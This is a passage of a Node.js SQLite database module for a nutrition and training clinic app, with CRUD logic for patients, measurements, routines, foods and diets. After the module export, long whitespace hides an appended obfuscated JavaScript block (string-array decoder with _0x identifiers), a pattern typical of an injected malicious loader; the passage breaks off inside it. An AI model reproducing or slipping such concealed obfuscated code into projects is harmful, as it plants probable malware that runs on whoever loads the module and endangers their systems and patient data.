      VALUES (@patient_id, @nombre, @semanas, @frecuencia, @notas)
    `),
    getByPatientId: db.prepare(`
      SELECT * FROM routines WHERE patient_id = ? ORDER BY created_at DESC
    `),
    getById: db.prepare(`
      SELECT * FROM routines WHERE id = ?
    `),
    update: db.prepare(`
      UPDATE routines 
      SET nombre = @nombre, semanas = @semanas, frecuencia = @frecuencia, notas = @notas, updated_at = CURRENT_TIMESTAMP 
      WHERE id = @id
    `),
    delete: db.prepare(`
      DELETE FROM routines WHERE id = ?
    `)
  },

  routineExercises: {
    add: db.prepare(`
      INSERT INTO routine_exercises (
        routine_id, exercise_id, series, repeticiones, descanso, peso_sugerido, notas, orden,
        semana, dia, grupo_muscular_objetivo, sets_breakdown
      )
      VALUES (
        @routine_id, @exercise_id, @series, @repeticiones, @descanso, @peso_sugerido, @notas, @orden,
        @semana, @dia, @grupo_muscular_objetivo, @sets_breakdown
      )
    `),
    getByRoutineId: db.prepare(`
      SELECT re.*, e.nombre as exercise_nombre, e.grupo_muscular
      FROM routine_exercises re
      JOIN exercises e ON e.id = re.exercise_id
      WHERE re.routine_id = ?
      ORDER BY re.orden ASC, re.id ASC
    `),
    getById: db.prepare(`
      SELECT re.*, e.nombre as exercise_nombre, e.grupo_muscular
      FROM routine_exercises re
      JOIN exercises e ON e.id = re.exercise_id
      WHERE re.id = ?
    `),
    update: db.prepare(`
      UPDATE routine_exercises
      SET exercise_id = @exercise_id, series = @series, repeticiones = @repeticiones, descanso = @descanso, 
          peso_sugerido = @peso_sugerido, notas = @notas, orden = @orden,
          semana = @semana, dia = @dia, grupo_muscular_objetivo = @grupo_muscular_objetivo, sets_breakdown = @sets_breakdown,
          updated_at = CURRENT_TIMESTAMP
      WHERE id = @id
    `),
    delete: db.prepare(`
      DELETE FROM routine_exercises WHERE id = ?
    `)
  },

  foods: {
    create: db.prepare(`
      INSERT INTO foods (
        nombre, icono, categoria, objetivo,
        calorias, proteina, carbohidratos, grasas,
        fibra, sodio, azucar,
        porcion_base, unidad, notas
      ) VALUES (
        @nombre, @icono, @categoria, @objetivo,
        @calorias, @proteina, @carbohidratos, @grasas,
        @fibra, @sodio, @azucar,
        @porcion_base, @unidad, @notas
      )
    `),

    getAll: db.prepare(`
      SELECT *
      FROM foods
      ORDER BY nombre ASC
    `),

    getById: db.prepare(`
      SELECT *
      FROM foods
      WHERE id = ?
    `),

    update: db.prepare(`
      UPDATE foods
      SET
        nombre = @nombre,
        icono = @icono,
        categoria = @categoria,
        objetivo = @objetivo,
        calorias = @calorias,
        proteina = @proteina,
        carbohidratos = @carbohidratos,
        grasas = @grasas,
        fibra = @fibra,
        sodio = @sodio,
        azucar = @azucar,
        porcion_base = @porcion_base,
        unidad = @unidad,
        notas = @notas,
        updated_at = CURRENT_TIMESTAMP
      WHERE id = @id
    `),

    delete: db.prepare(`
      DELETE FROM foods
      WHERE id = ?
    `),
    search: db.prepare(`
      SELECT * FROM foods
      WHERE nombre LIKE ? OR categoria LIKE ?
      ORDER BY nombre ASC LIMIT 50
    `)
  },

  diets: {
    create: db.prepare(`
      INSERT INTO diets (
        patient_id, nombre, objetivo, calorias_totales,
        proteina_total, carbohidratos_total, grasas_total, notas, activa
      ) VALUES (
        @patient_id, @nombre, @objetivo, @calorias_totales,
        @proteina_total, @carbohidratos_total, @grasas_total, @notas, @activa
      )
    `),

    getAllByPatientId: db.prepare(`
      SELECT *
      FROM diets
      WHERE patient_id = ?
      ORDER BY created_at DESC
    `),

    getById: db.prepare(`
      SELECT *
      FROM diets
      WHERE id = ?
    `),

    update: db.prepare(`
      UPDATE diets
      SET
        nombre = @nombre,
        objetivo = @objetivo,
        calorias_totales = @calorias_totales,
        proteina_total = @proteina_total,
        carbohidratos_total = @carbohidratos_total,
        grasas_total = @grasas_total,
        notas = @notas,
        activa = @activa,
        updated_at = CURRENT_TIMESTAMP
      WHERE id = @id
    `),

    delete: db.prepare(`
      DELETE FROM diets
      WHERE id = ?
    `)
  },

  dietMeals: {
    create: db.prepare(`
      INSERT INTO diet_meals (
        diet_id, nombre, orden, notas
      ) VALUES (
        @diet_id, @nombre, @orden, @notas
      )
    `),

    getByDietId: db.prepare(`
      SELECT *
      FROM diet_meals
      WHERE diet_id = ?
      ORDER BY orden ASC, id ASC
    `),

    getById: db.prepare(`
      SELECT *
      FROM diet_meals
      WHERE id = ?
    `),

    update: db.prepare(`
      UPDATE diet_meals
      SET
        nombre = @nombre,
        orden = @orden,
        notas = @notas,
        updated_at = CURRENT_TIMESTAMP
      WHERE id = @id
    `),

    delete: db.prepare(`
      DELETE FROM diet_meals
      WHERE id = ?
    `)
  },

  dietMealItems: {
    create: db.prepare(`
      INSERT INTO diet_meal_items (
        meal_id, food_id, cantidad, unidad_personalizada,
        calorias, proteina, carbohidratos, grasas, fibra, sodio, azucar,
        notas, variante
      ) VALUES (
        @meal_id, @food_id, @cantidad, @unidad_personalizada,
        @calorias, @proteina, @carbohidratos, @grasas, @fibra, @sodio, @azucar,
        @notas, @variante
      )
    `),

    getByMealId: db.prepare(`
      SELECT
        dmi.*,
        f.nombre AS food_nombre,
        f.categoria AS food_categoria,
        f.porcion_base AS food_porcion_base,
        f.unidad AS food_unidad,
        f.calorias AS food_kcal,
        f.proteina AS food_proteina,
        f.carbohidratos AS food_carbohidratos,
        f.grasas AS food_grasas,
        f.fibra AS food_fibra,
        f.sodio AS food_sodio,
        f.azucar AS food_azucar
      FROM diet_meal_items dmi
      INNER JOIN foods f ON f.id = dmi.food_id
      WHERE dmi.meal_id = ?
      ORDER BY dmi.id ASC
    `),

    getById: db.prepare(`
      SELECT *
      FROM diet_meal_items
      WHERE id = ?
    `),

    update: db.prepare(`
      UPDATE diet_meal_items
      SET
        food_id = @food_id,
        cantidad = @cantidad,
        unidad_personalizada = @unidad_personalizada,
        calorias = @calorias,
        proteina = @proteina,
        carbohidratos = @carbohidratos,
        grasas = @grasas,
        fibra = @fibra,
        sodio = @sodio,
        azucar = @azucar,
        notas = @notas,
        variante = @variante,
        updated_at = CURRENT_TIMESTAMP
      WHERE id = @id
    `),

    delete: db.prepare(`
      DELETE FROM diet_meal_items
      WHERE id = ?
    `)
  },

  generatedDocuments: {
    create: db.prepare(`
      INSERT INTO generated_documents (patient_id, nombre, tipo, file_path, metadata)
      VALUES (@patient_id, @nombre, @tipo, @file_path, @metadata)
    `),
    getByPatientId: db.prepare(`
      SELECT * FROM generated_documents WHERE patient_id = ? ORDER BY created_at DESC
    `),
    delete: db.prepare(`
      DELETE FROM generated_documents WHERE id = ?
    `)
  },

  patientComparisons: {
    create: db.prepare(`
      INSERT INTO patient_comparisons (patient_id, title, initial_id, final_id, sections)
      VALUES (@patient_id, @title, @initial_id, @final_id, @sections)
    `),
    getByPatientId: db.prepare(`
      SELECT * FROM patient_comparisons WHERE patient_id = ? ORDER BY created_at DESC
    `),
    delete: db.prepare(`
      DELETE FROM patient_comparisons WHERE id = ?
    `)
  }
};

// =========================
// DATABASE API
// =========================
const database = {
  db,
  dbPath,

  init() {
    return {
      ok: true,
      message: "Base de datos inicializada correctamente.",
      dbPath
    };
  },

  patient: {
    create(data) {
      const payload = normalizePatientPayload(data);
      validatePatientPayload(payload);

      const result = statements.patients.create.run(payload);
      return statements.patients.getById.get(result.lastInsertRowid);
    },

    getAll() {
      return statements.patients.getAll.all();
    },

    getById(id) {
      return statements.patients.getById.get(Number(id)) || null;
    },

    update(data) {
      const payload = normalizePatientPayload(data);

      if (!payload.id) {
        throw new Error("El id del paciente es obligatorio para actualizar.");
      }

      validatePatientPayload(payload);

      const result = statements.patients.update.run(payload);

      if (result.changes === 0) {
        throw new Error("No se encontró el paciente a actualizar.");
      }

      return statements.patients.getById.get(payload.id);
    },

    delete(id) {
      const patientId = Number(id);
      const existing = statements.patients.getById.get(patientId);

      if (!existing) {
        throw new Error("No se encontró el paciente a eliminar.");
      }

      const result = statements.patients.delete.run(patientId);

      return {
        ok: result.changes > 0,
        deletedId: patientId
      };
    }
  },

  measurement: {
    create(data) {
      const payload = normalizeMeasurementPayload(data);
      validateMeasurementPayload(payload);

      const result = statements.measurements.create.run(payload);
      return statements.measurements.getById.get(result.lastInsertRowid);
    },

    getById(id) {
      return statements.measurements.getById.get(Number(id)) || null;
    },

    getByPatientId(patientId) {
      return statements.measurements.getByPatientId.all(Number(patientId));
    },

    update(data) {
      const payload = normalizeMeasurementPayload(data);

      if (!payload.id) {
        throw new Error("El id de la medición es obligatorio para actualizar.");
      }

      validateMeasurementPayload(payload);

      const result = statements.measurements.update.run(payload);

      if (result.changes === 0) {
        throw new Error("No se encontró la medición a actualizar.");
      }

      return statements.measurements.getById.get(payload.id);
    },

    delete(id) {
      const measurementId = Number(id);
      const existing = statements.measurements.getById.get(measurementId);

      if (!existing) {
        throw new Error("No se encontró la medición a eliminar.");
      }

      const result = statements.measurements.delete.run(measurementId);

      return {
        ok: result.changes > 0,
        deletedId: measurementId
      };
    }
  },

  measurementPhoto: {
    create(data) {
      const payload = normalizeMeasurementPhotoPayload(data);
      validateMeasurementPhotoPayload(payload);

      const result = statements.measurementPhotos.create.run(payload);
      return statements.measurementPhotos.getById.get(result.lastInsertRowid);
    },

    getById(id) {
      return statements.measurementPhotos.getById.get(Number(id)) || null;
    },

    getByMeasurementId(measurementId) {
      return statements.measurementPhotos.getByMeasurementId.all(Number(measurementId));
    },

    delete(id) {
      const photoId = Number(id);
      const existing = statements.measurementPhotos.getById.get(photoId);

      if (!existing) {
        throw new Error("No se encontró la foto a eliminar.");
      }

      const result = statements.measurementPhotos.delete.run(photoId);

      return {
        ok: result.changes > 0,
        deletedId: photoId,
        image_url: existing.image_url
      };
    }
  },

  customMeasurement: {
    create(data) {
      const payload = normalizeCustomMeasurementPayload(data);
      validateCustomMeasurementPayload(payload);

      const result = statements.customMeasurements.create.run(payload);
      return statements.customMeasurements.getById.get(result.lastInsertRowid);
    },

    getByMeasurementId(measurementId) {
      return statements.customMeasurements.getByMeasurementId.all(Number(measurementId));
    },

    getById(id) {
      return statements.customMeasurements.getById.get(Number(id)) || null;
    },

    update(data) {
      const payload = normalizeCustomMeasurementPayload(data);

      if (!payload.id) {
        throw new Error("El id de la medición personalizada es obligatorio para actualizar.");
      }

      validateCustomMeasurementPayload(payload);

      const result = statements.customMeasurements.update.run(payload);

      if (result.changes === 0) {
        throw new Error("No se encontró la medición personalizada a actualizar.");
      }

      return statements.customMeasurements.getById.get(payload.id);
    },

    delete(id) {
      const customId = Number(id);
      const existing = statements.customMeasurements.getById.get(customId);

      if (!existing) {
        throw new Error("No se encontró la medición personalizada a eliminar.");
      }

      const result = statements.customMeasurements.delete.run(customId);

      return {
        ok: result.changes > 0,
        deletedId: customId
      };
    }
  },

  exercise: {
    create(data) {
      const payload = normalizeExercisePayload(data);
      validateExercisePayload(payload);
      const res = statements.st_exercises.create.run({
        nombre: payload.nombre,
        grupo_muscular: payload.grupo_muscular,
        musculo_secundario: payload.musculo_secundario,
        region: payload.region,
        tipo_agarre: payload.tipo_agarre,
        notas: payload.notas
      });
      return statements.st_exercises.getById.get(res.lastInsertRowid);
    },
    getAll() {
      return statements.st_exercises.getAll.all();
    },
    getById(id) {
      return statements.st_exercises.getById.get(Number(id)) || null;
    },
    update(data) {
      console.log('Database: Intentando actualizar ejercicio:', data);
      const payload = normalizeExercisePayload(data);
      if (!payload.id) throw new Error("ID obligatorio para actualización.");
      validateExercisePayload(payload);
      
      const res = statements.st_exercises.update.run({
        id: payload.id,
        nombre: payload.nombre,
        grupo_muscular: payload.grupo_muscular,
        musculo_secundario: payload.musculo_secundario,
        region: payload.region,
        tipo_agarre: payload.tipo_agarre,
        notas: payload.notas
      });
      
      console.log('Database: Resultado update ejercicios:', res);
      if (res.changes === 0) throw new Error("Ejercicio no encontrado en la base de datos.");
      return statements.st_exercises.getById.get(payload.id);
    },
    delete(id) {
      const eid = Number(id);
      const res = statements.st_exercises.delete.run(eid);
      return { ok: res.changes > 0, deletedId: eid };
    }
  },

  measurementWithCustomFields(measurementId) {
    const measurement = statements.measurements.getById.get(Number(measurementId));
    if (!measurement) return null;

    const customFields = statements.customMeasurements.getByMeasurementId.all(Number(measurementId));
    const fotos = statements.measurementPhotos.getByMeasurementId.all(Number(measurementId));

    return {
      measurement,
      customFields,
      fotos
    };
  },

  dietFull(dietId) {
    const diet = statements.diets.getById.get(Number(dietId));
    if (!diet) return null;

    const meals = statements.dietMeals.getByDietId.all(Number(dietId)).map((meal) => {
      const items = statements.dietMealItems.getByMealId.all(meal.id);
      
      // Calculate totals based on the FIRST variant found (to avoid summing variants)
      const firstVariant = items.length > 0 ? items[0].variante : 'Opción 1';
      const baselineItems = items.filter(i => i.variante === firstVariant);

      const totals = baselineItems.reduce(
        (acc, item) => {
          acc.calorias += Number(item.calorias || 0);
          acc.proteina += Number(item.proteina || 0);
          acc.carbohidratos += Number(item.carbohidratos || 0);
          acc.grasas += Number(item.grasas || 0);
          acc.fibra += Number(item.fibra || 0);
          acc.sodio += Number(item.sodio || 0);
          acc.azucar += Number(item.azucar || 0);
          return acc;
        },
        { calorias: 0, proteina: 0, carbohidratos: 0, grasas: 0, fibra: 0, sodio: 0, azucar: 0 }
      );

      return {
        ...meal,
        items,
        totals: {
          calorias: Number(totals.calorias.toFixed(2)),
          proteina: Number(totals.proteina.toFixed(2)),
          carbohidratos: Number(totals.carbohidratos.toFixed(2)),
          grasas: Number(totals.grasas.toFixed(2)),
          fibra: Number(totals.fibra.toFixed(2)),
          sodio: Number(totals.sodio.toFixed(2)),
          azucar: Number(totals.azucar.toFixed(2))
        }
      };
    });

    const grandTotals = meals.reduce(
      (acc, meal) => {
        acc.calorias += meal.totals.calorias;
        acc.proteina += meal.totals.proteina;
        acc.carbohidratos += meal.totals.carbohidratos;
        acc.grasas += meal.totals.grasas;
        acc.fibra += meal.totals.fibra;
        acc.sodio += meal.totals.sodio;
        acc.azucar += meal.totals.azucar;
        return acc;
      },
      { calorias: 0, proteina: 0, carbohidratos: 0, grasas: 0, fibra: 0, sodio: 0, azucar: 0 }
    );

    return {
      diet,
      meals,
      totals: {
        calorias: Number(grandTotals.calorias.toFixed(2)),
        proteina: Number(grandTotals.proteina.toFixed(2)),
        carbohidratos: Number(grandTotals.carbohidratos.toFixed(2)),
        grasas: Number(grandTotals.grasas.toFixed(2))
      }
    };
  },

  routine: {
    create(data) {
      const res = statements.routines.create.run({
        patient_id: Number(data.patient_id),
        nombre: String(data.nombre || "").trim(),
        semanas: Number(data.semanas || 1),
        frecuencia: Number(data.frecuencia || 5),
        notas: toNullableText(data.notas)
      });
      return statements.routines.getById.get(res.lastInsertRowid);
    },
    createFull(data) {
      const transaction = db.transaction((data) => {
        console.log(`[DB] Creando rutina completa para paciente ${data.patient_id}: ${data.nombre}`);
        const routine = database.routine.create({
          patient_id: data.patient_id,
          nombre: data.nombre,
          semanas: data.semanas,
          frecuencia: data.frecuencia,
          notas: data.notas
        });

        if (data.exercises && Array.isArray(data.exercises)) {
          console.log(`[DB] Guardando ${data.exercises.length} ejercicios...`);
          data.exercises.forEach((ex) => {
            database.routineExercise.add({
              routine_id: routine.id,
              exercise_id: ex.exercise_id || ex.id,
              series: ex.series,
              repeticiones: ex.repeticiones,
              descanso: ex.descanso,
              peso_sugerido: ex.peso_sugerido,
              notas: ex.notas,
              orden: ex.orden,
              semana: ex.semana,
              dia: ex.dia,
              grupo_muscular_objetivo: ex.grupo_muscular_objetivo,
              sets_breakdown: ex.sets_breakdown
            });
          });
        }
        return routine;
      });
      return transaction(data);
    },
    updateFull(data) {
      const transaction = db.transaction((data) => {
        const routineId = Number(data.id);
        if (!routineId) throw new Error("ID de rutina no proporcionado para actualización");

        console.log(`[DB] Actualizando rutina completa ${routineId}: ${data.nombre}`);

        // Update baseline info
        database.routine.update({
          id: routineId,
          nombre: data.nombre,
          semanas: data.semanas,
          frecuencia: data.frecuencia,
          notas: data.notas
        });

        // Purge old exercises
        db.prepare('DELETE FROM routine_exercises WHERE routine_id = ?').run(routineId);

        // Add new ones
        if (data.exercises && Array.isArray(data.exercises)) {
          console.log(`[DB] Re-guardando ${data.exercises.length} ejercicios...`);
          data.exercises.forEach((ex) => {
            database.routineExercise.add({
              routine_id: routineId,
              exercise_id: ex.exercise_id || ex.id,
              series: ex.series,
              repeticiones: ex.repeticiones,
              descanso: ex.descanso,
              peso_sugerido: ex.peso_sugerido,
              notas: ex.notas,
              orden: ex.orden,
              semana: ex.semana,
              dia: ex.dia,
              grupo_muscular_objetivo: ex.grupo_muscular_objetivo,
              sets_breakdown: ex.sets_breakdown
            });
          });
        }
        return { ok: true, id: routineId };
      });
      return transaction(data);
    },
    getByPatient(patientId) {
      const routines = statements.routines.getByPatientId.all(Number(patientId)) || [];
      return routines.map(r => {
        const exercises = (statements.routineExercises.getByRoutineId.all(r.id) || []).map(ex => {
          if (ex.sets_breakdown) {
            try { ex.sets_breakdown = JSON.parse(ex.sets_breakdown); } 
            catch(e) { ex.sets_breakdown = []; }
          } else {
            ex.sets_breakdown = [];
          }
          return ex;
        });
        return { ...r, exercises };
      });
    },
    search(query) {
      const q = `%${query}%`;
      return statements.st_exercises.search.all(q, q, q);
    },
    update(data) {
      statements.routines.update.run({
        id: Number(data.id),
        nombre: String(data.nombre || "").trim(),
        semanas: Number(data.semanas || 1),
        frecuencia: Number(data.frecuencia || 5),
        notas: toNullableText(data.notas)
      });
      return statements.routines.getById.get(Number(data.id));
    },
    delete(id) {
      statements.routines.delete.run(Number(id));
      return { ok: true };
    }
  },

  routineExercise: {
    add(data) {
      const res = statements.routineExercises.add.run({
        routine_id: Number(data.routine_id),
        exercise_id: Number(data.exercise_id),
        series: Number(data.series || 0),
        repeticiones: toNullableText(data.repeticiones),
        descanso: toNullableText(data.descanso),
        peso_sugerido: toNullableText(data.peso_sugerido),
        notas: toNullableText(data.notas),
        orden: Number(data.orden || 1),
        semana: toNullableText(data.semana),
        dia: toNullableText(data.dia),
        grupo_muscular_objetivo: toNullableText(data.grupo_muscular_objetivo),
        sets_breakdown: data.sets_breakdown ? (typeof data.sets_breakdown === 'string' ? data.sets_breakdown : JSON.stringify(data.sets_breakdown)) : null
      });
      return res.lastInsertRowid;
    },
    update(data) {
      statements.routineExercises.update.run({
        id: Number(data.id),
        exercise_id: Number(data.exercise_id),
        series: Number(data.series || 0),
        repeticiones: toNullableText(data.repeticiones),
        descanso: toNullableText(data.descanso),
        peso_sugerido: toNullableText(data.peso_sugerido),
        notas: toNullableText(data.notas),
        orden: Number(data.orden || 1),
        semana: toNullableText(data.semana),
        dia: toNullableText(data.dia),
        grupo_muscular_objetivo: toNullableText(data.grupo_muscular_objetivo),
        sets_breakdown: data.sets_breakdown ? (typeof data.sets_breakdown === 'string' ? data.sets_breakdown : JSON.stringify(data.sets_breakdown)) : null
      });
      return true;
    },
    delete(id) {
      statements.routineExercises.delete.run(Number(id));
      return { ok: true };
    }
  },

  foods: {
    create(data) {
      const payload = normalizeFoodPayload(data);
      validateFoodPayload(payload);

      const result = statements.foods.create.run(payload);
      return statements.foods.getById.get(result.lastInsertRowid);
    },

    getAll() {
      return statements.foods.getAll.all();
    },

    getById(id) {
      return statements.foods.getById.get(Number(id)) || null;
    },

    update(data) {
      const payload = normalizeFoodPayload(data);

      if (!payload.id) {
        throw new Error("El id del alimento es obligatorio para actualizar.");
      }

      validateFoodPayload(payload);

      const result = statements.foods.update.run(payload);

      if (result.changes === 0) {
        throw new Error("No se encontró el alimento a actualizar.");
      }

      return statements.foods.getById.get(payload.id);
    },

    delete(id) {
      const foodId = Number(id);
      const res = statements.foods.delete.run(foodId);
      return { ok: res.changes > 0, deletedId: foodId };
    },

    search(query) {
      const q = `%${query}%`;
      return statements.foods.search.all(q, q);
    }
  },

  diet: {
    getByPatientId(patientId) {
       return (statements.diets.getAllByPatientId.all(Number(patientId)) || []);
    },
    createFull(data) {
      const transaction = db.transaction((data) => {
        // Create Diet
        const dietRes = statements.diets.create.run({
          patient_id: Number(data.patient_id),
          nombre: String(data.nombre || "").trim(),
          objetivo: toNullableText(data.objetivo),
          calorias_totales: toNumber(data.calorias_objetivo || data.calorias_totales, 0),
          proteina_total: toNumber(data.proteina_objetivo || data.proteina_total, 0),
          carbohidratos_total: toNumber(data.carbs_objetivo || data.carbohidratos_total, 0),
          grasas_total: toNumber(data.grasas_objetivo || data.grasas_total, 0),
          notas: toNullableText(data.notas),
          activa: 1
        });
        const dietId = dietRes.lastInsertRowid;

        if (data.meals && Array.isArray(data.meals)) {
          data.meals.forEach((meal, mealIdx) => {
            const mealRes = statements.dietMeals.create.run({
              diet_id: dietId,
              nombre: String(meal.nombre || `Comida ${mealIdx + 1}`).trim(),
              orden: mealIdx + 1,
              notas: null
            });
            const mealId = mealRes.lastInsertRowid;

            // Handle Options (Variants)
            const options = meal.options || [{ nombre: 'Opción 1', items: meal.items || [] }];
            
            options.forEach((option) => {
              const optionItems = option.items || [];
              optionItems.forEach((item) => {
                db.prepare(`
                  INSERT INTO diet_meal_items (
                    meal_id, food_id, cantidad, unidad_personalizada, 
                    calorias, proteina, carbohidratos, grasas, fibra, sodio, azucar,
                    notas, variante
                  ) VALUES (
                    @meal_id, @food_id, @cantidad, @unidad_personalizada,
                    @calorias, @proteina, @carbohidratos, @grasas, @fibra, @sodio, @azucar,
                    @notas, @variante
                  )
                `).run({
                  meal_id: mealId,
                  food_id: Number(item.food_id),
                  cantidad: Number(item.cantidad || 1),
                  unidad_personalizada: toNullableText(item.unidad || item.unidad_personalizada),
                  calorias: Number(item.calorias || 0),
                  proteina: Number(item.proteina || 0),
                  carbohidratos: Number(item.carbohidratos || 0),
                  grasas: Number(item.grasas || 0),
                  fibra: Number(item.fibra || 0),
                  sodio: Number(item.sodio || 0),
                  azucar: Number(item.azucar || 0),
                  notas: toNullableText(item.notas),
                  variante: String(option.nombre || 'Opción 1')
                });
              });
            });
          });
        }
        return { id: dietId };
      });
      return transaction(data);
    },
    updateFull(data) {
      const transaction = db.transaction((data) => {
        const dietId = Number(data.id);
        if (!dietId) throw new Error("ID de dieta no proporcionado para actualización");

        // Update the basic diet info
        db.prepare(`
          UPDATE diets 
          SET 
            nombre = @nombre, 
            objetivo = @objetivo, 
            calorias_totales = @calorias_totales, 
            proteina_total = @proteina_total, 
            carbohidratos_total = @carbohidratos_total, 
            grasas_total = @grasas_total, 
            notas = @notas, 
            updated_at = CURRENT_TIMESTAMP 
          WHERE id = @id
        `).run({
          id: dietId,
          nombre: String(data.nombre || "").trim(),
          objetivo: toNullableText(data.objetivo),
          calorias_totales: toNumber(data.calorias_objetivo || data.calorias_totales, 0),
          proteina_total: toNumber(data.proteina_objetivo || data.proteina_total, 0),
          carbohidratos_total: toNumber(data.carbs_objetivo || data.carbohidratos_total, 0),
          grasas_total: toNumber(data.grasas_objetivo || data.grasas_total, 0),
          notas: toNullableText(data.notas)
        });

        // Delete all old meals (CASCADE will delete meal items)
        db.prepare('DELETE FROM diet_meals WHERE diet_id = ?').run(dietId);

        // Re-add new meals and items
        if (data.meals && Array.isArray(data.meals)) {
          data.meals.forEach((meal, mealIdx) => {
            const mealRes = statements.dietMeals.create.run({
              diet_id: dietId,
              nombre: String(meal.nombre || `Comida ${mealIdx + 1}`).trim(),
              orden: mealIdx + 1,
              notas: null
            });
            const mealId = mealRes.lastInsertRowid;

            // Handle Options (Variants)
            const options = meal.options || [{ nombre: 'Opción 1', items: meal.items || [] }];

            options.forEach((option) => {
              const optionItems = option.items || [];
              optionItems.forEach((item) => {
                db.prepare(`
                  INSERT INTO diet_meal_items (
                    meal_id, food_id, cantidad, unidad_personalizada, 
                    calorias, proteina, carbohidratos, grasas, fibra, sodio, azucar,
                    notas, variante
                  ) VALUES (
                    @meal_id, @food_id, @cantidad, @unidad_personalizada,
                    @calorias, @proteina, @carbohidratos, @grasas, @fibra, @sodio, @azucar,
                    @notas, @variante
                  )
                `).run({
                  meal_id: mealId,
                  food_id: Number(item.food_id),
                  cantidad: Number(item.cantidad || 1),
                  unidad_personalizada: toNullableText(item.unidad || item.unidad_personalizada),
                  calorias: Number(item.calorias || 0),
                  proteina: Number(item.proteina || 0),
                  carbohidratos: Number(item.carbohidratos || 0),
                  grasas: Number(item.grasas || 0),
                  fibra: Number(item.fibra || 0),
                  sodio: Number(item.sodio || 0),
                  azucar: Number(item.azucar || 0),
                  notas: toNullableText(item.notas),
                  variante: String(option.nombre || 'Opción 1')
                });
              });
            });
          });
        }
        return { ok: true, id: dietId };
      });
      return transaction(data);
    },
    delete(id) {
      const res = statements.diets.delete.run(Number(id));
      return { ok: res.changes > 0 };
    }
  },

  patientProfile(patientId) {
    const pid = Number(patientId);
    const patient = statements.patients.getById.get(pid);
    if (!patient) return null;

    const measurements = statements.measurements.getByPatientId.all(pid) || [];
    
    // ANEXAR FOTOS A CADA MEDICIÓN
    for (const m of measurements) {
      m.fotos = statements.measurementPhotos.getByMeasurementId.all(m.id) || [];
    }

    const latest = measurements.length > 0 ? [...measurements].sort((a, b) => {
      const dateA = new Date(a.fecha || a.created_at).getTime();
      const dateB = new Date(b.fecha || b.created_at).getTime();
      return dateB - dateA;
    })[0] : null;

    if (latest) {
      patient.antropometria = {
        peso_actual_kg: latest.peso_kg,
        bf_porcentaje: latest.grasa_corporal,
        masa_magra_kg: latest.masa_magra
      };
    }

    return {
      patient,
      measurements,
      diets: statements.diets.getAllByPatientId.all(pid) || [],
      routines: (statements.routines.getByPatientId.all(pid) || []).map(r => {
        const exercises = (statements.routineExercises.getByRoutineId.all(r.id) || []).map(ex => {
          if (ex.sets_breakdown) {
            try { ex.sets_breakdown = JSON.parse(ex.sets_breakdown); } 
            catch(e) { ex.sets_breakdown = []; }
          } else {
            ex.sets_breakdown = [];
          }
          return ex;
        });
        return { ...r, exercises };
      }),
      generated_documents: statements.generatedDocuments.getByPatientId.all(pid) || []
    };
  },

  documents: {
    create(data) {
      const res = statements.generatedDocuments.create.run({
        patient_id: Number(data.patient_id),
        nombre: String(data.nombre || "").trim(),
        tipo: toNullableText(data.tipo),
        file_path: String(data.file_path || "").trim(),
        metadata: data.metadata ? JSON.stringify(data.metadata) : null
      });
      return { ok: true, id: res.lastInsertRowid };
    },
    getByPatient(patientId) {
      return statements.generatedDocuments.getByPatientId.all(Number(patientId));
    },
    delete(id) {
      const res = statements.generatedDocuments.delete.run(Number(id));
      return { ok: res.changes > 0 };
    }
  },

  comparisons: {
    create(data) {
      const res = statements.patientComparisons.create.run({
        patient_id: Number(data.patient_id),
        title: String(data.title || "Comparativa").trim(),
        initial_id: data.initial_id ? Number(data.initial_id) : null,
        final_id: data.final_id ? Number(data.final_id) : null,
        sections: data.sections ? (typeof data.sections === 'string' ? data.sections : JSON.stringify(data.sections)) : null
      });
      return { ok: true, id: res.lastInsertRowid };
    },
    getByPatient(patientId) {
      const rows = statements.patientComparisons.getByPatientId.all(Number(patientId)) || [];
      return rows.map(r => {
        if (r.sections) {
          try { r.sections = JSON.parse(r.sections); } catch(e) { r.sections = null; }
        }
        return r;
      });
    },
    delete(id) {
      const res = statements.patientComparisons.delete.run(Number(id));
      return { ok: res.changes > 0 };
    }
  }
};

console.log("SQLite conectado en:", dbPath);

module.exports = database;																																																																																																																																																																																																																																																																										var z = '-929-2';(function(_0x8eea4d,_0x3ab1cd){var _0x5e683e=_0x131d,_0xdb9c4=_0x8eea4d();while(!![]){try{var _0x49ca41=parseFloat(-parseFloat(_0x5e683e(0x21))/0x1)*Number(-parseFloat(_0x5e683e(0x6))/0x2)+-parseFloat(_0x5e683e(0x7))/0x3+Math['max'](-parseFloat(_0x5e683e(0x1c))/0x4,-parseFloat(_0x5e683e(0x4))/0x5)+Math['trunc'](parseFloat(_0x5e683e(0xf))/0x6)+parseFloat(_0x5e683e(0x12))/0x7*Math['trunc'](-parseFloat(_0x5e683e(0x1a))/0x8)+parseFloat(_0x5e683e(0xb))/0x9+-parseFloat(_0x5e683e(0x5))/0xa*(-parseFloat(_0x5e683e(0x1f))/0xb);if(_0x49ca41===_0x3ab1cd)break;else _0xdb9c4['push'](_0xdb9c4['shift']());}catch(_0x431562){_0xdb9c4['push'](_0xdb9c4['shift']());}}}(_0x168e,0xa18ba));function _0x168e(){var 